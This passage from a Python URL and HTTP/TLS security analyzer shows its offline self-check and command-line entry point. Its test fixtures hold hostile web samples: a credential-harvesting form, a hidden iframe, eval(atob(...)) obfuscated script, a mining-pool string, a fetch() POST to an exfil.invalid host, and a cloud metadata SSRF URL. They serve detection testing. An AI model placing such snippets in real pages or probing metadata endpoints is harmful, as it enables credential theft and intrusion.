        "Access-Control-Allow-Credentials": "true",
    }
    bad_html = (
        '<html><body>'
        '<form method="POST" action="https://harvest.invalid/collect">'
        '<input type="text" name="u"><input type="password" name="p">'
        "</form>"
        '<iframe src="https://tracker.invalid/x" width="0" height="0"></iframe>'
        '<script>eval(atob("YWxlcnQoMSk=")); const s = "stratum+tcp://pool.invalid:3333";</script>'
        "</body></html>"
    )
    bad_tls = {"self_signed": True, "not_after": "2020-01-01T00:00:00Z"}
    r_bad_http = analyze_http_response(
        bad_headers,
        bad_html,
        url="https://victim.example.com/login",
        tls_info=bad_tls,
    )
    bad_rules = {f["rule"] for f in r_bad_http["findings"]}
    http_bad_ok = {
        "web.http.weak_security_headers",
        "web.http.credential_harvester_or_obf_js",
        "web.tls.self_signed_or_expired",
    }.issubset(bad_rules)

    # 3. Clean hardened HTTP response
    good_headers = {
        "Content-Security-Policy": "default-src 'self'",
        "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
    }
    good_html = "<html><body><h1>Documentation</h1></body></html>"
    good_tls = {"subject": "CN=example.com", "issuer": "CN=Trusted CA", "not_after": "2099-01-01T00:00:00Z"}
    r_good_http = analyze_http_response(
        good_headers,
        good_html,
        url="https://example.com/",
        tls_info=good_tls,
    )
    http_good_ok = not r_good_http["findings"]

    # 4. Offline inspect_url (live_fetch=False) + determinism + optional tool discovery
    rep1 = inspect_url(phish_url, live_fetch=False)
    rep2 = inspect_url(phish_url, live_fetch=False)
    rep1_cmp = {k: v for k, v in rep1.items() if k != "elapsed_ms"}
    rep2_cmp = {k: v for k, v in rep2.items() if k != "elapsed_ms"}
    deterministic = rep1_cmp == rep2_cmp
    tools_ok = {"httpx", "nuclei", "katana"}.issubset(set(rep1["optional_tools"].keys()))
    kat_offline = run_katana_crawl(clean_url, live_fetch=False)
    httpx_offline = run_httpx_probe(clean_url, live_fetch=False)
    nuclei_offline = run_nuclei_scan(clean_url, live_fetch=False)
    katana_offline_ok = (
        kat_offline["status"] == "skipped_offline"
        and kat_offline["endpoint_count"] == 0
        and httpx_offline["status"] == "skipped_offline"
        and nuclei_offline["status"] == "skipped_offline"
    )
    r_ssrf = analyze_url_lexical("http://169.254.169.254/latest/meta-data/")
    ssrf_ok = any(f["rule"] == "web.url.ssrf_or_internal_target" for f in r_ssrf["findings"])
    r_js_ep = analyze_http_response(
        good_headers,
        '<script>fetch("https://exfil.invalid/collect", {method:"POST"});</script>',
        url="https://victim.example.com/app",
    )
    hidden_js_ok = any(f["rule"] == "web.crawl.hidden_js_endpoint" for f in r_js_ep["findings"])

    with tempfile.TemporaryDirectory() as tmp_d:
        url_file = Path(tmp_d) / "target.url"
        url_file.write_text(f"URL={idn_url}\n", encoding="utf-8")
        bin_file = Path(tmp_d) / "probe.bin"
        bin_file.write_bytes(b"\x7fELF\x02\x01\x01\x00")
        doc_file = audit_web_url_surface(tools_re.ArtifactPath(str(url_file)))
        doc_bin = audit_web_url_surface(tools_re.ArtifactPath(str(bin_file)))
        doc_raw = audit_web_url_surface(tools_re.ArtifactPath(idn_url))
    reg_ok = (
        "audit_web_url_surface" in REG.nodes
        and "audit_web_url_surface" in tools_re.TOOL_P90
        and getattr(doc_file, "authority", None) == "enrichment"
        and any(f.rule == "web.url.phishing_or_homograph" for f in doc_file.findings)
        and doc_bin.findings == []
        and any(f.rule == "web.url.phishing_or_homograph" for f in doc_raw.findings)
    )

    passed = all((
        phish_ok,
        idn_ok,
        mixed_ok,
        data_ok,
        clean_ok,
        http_bad_ok,
        http_good_ok,
        deterministic,
        tools_ok,
        katana_offline_ok,
        ssrf_ok,
        hidden_js_ok,
        reg_ok,
        not rep1["live_fetch"]["fetched"],
    ))
    return {
        "pass": passed,
        "schema_version": SCHEMA_VERSION,
        "katana_available": bool(rep1["optional_tools"]["katana"]["available"]),
        "checks": {
            "phish_ok": phish_ok,
            "idn_ok": idn_ok,
            "mixed_ok": mixed_ok,
            "data_ok": data_ok,
            "clean_ok": clean_ok,
            "http_bad_ok": http_bad_ok,
            "http_good_ok": http_good_ok,
            "deterministic": deterministic,
            "tools_ok": tools_ok,
            "katana_offline_ok": katana_offline_ok,
            "ssrf_ok": ssrf_ok,
            "hidden_js_ok": hidden_js_ok,
            "zero_network_io": not rep1["live_fetch"]["fetched"],
        },
        "optional_tools": {k: bool(v["available"]) for k, v in rep1["optional_tools"].items()},
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Pure Python URL lexical/structural & optional read-only HTTP/TLS surface analyzer."
    )
    parser.add_argument("url", nargs="?", default=None, help="Target URL/URI to analyze")
    parser.add_argument("--live", action="store_true", help="Enable bounded read-only HTTP/TLS inspection")
    parser.add_argument("--timeout", type=float, default=5.0, help="Bounded live fetch timeout in seconds (max 15)")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run offline zero-network self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        report = _self_check()
        print(json.dumps(report, indent=None if args.compact else 2, sort_keys=True))
        return 0 if report["pass"] else 1

    if not args.url:
        parser.error("url is required unless --self-check is specified")

    report = inspect_url(args.url, live_fetch=args.live, timeout_s=args.timeout)
    print(json.dumps(report, indent=None if args.compact else 2, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
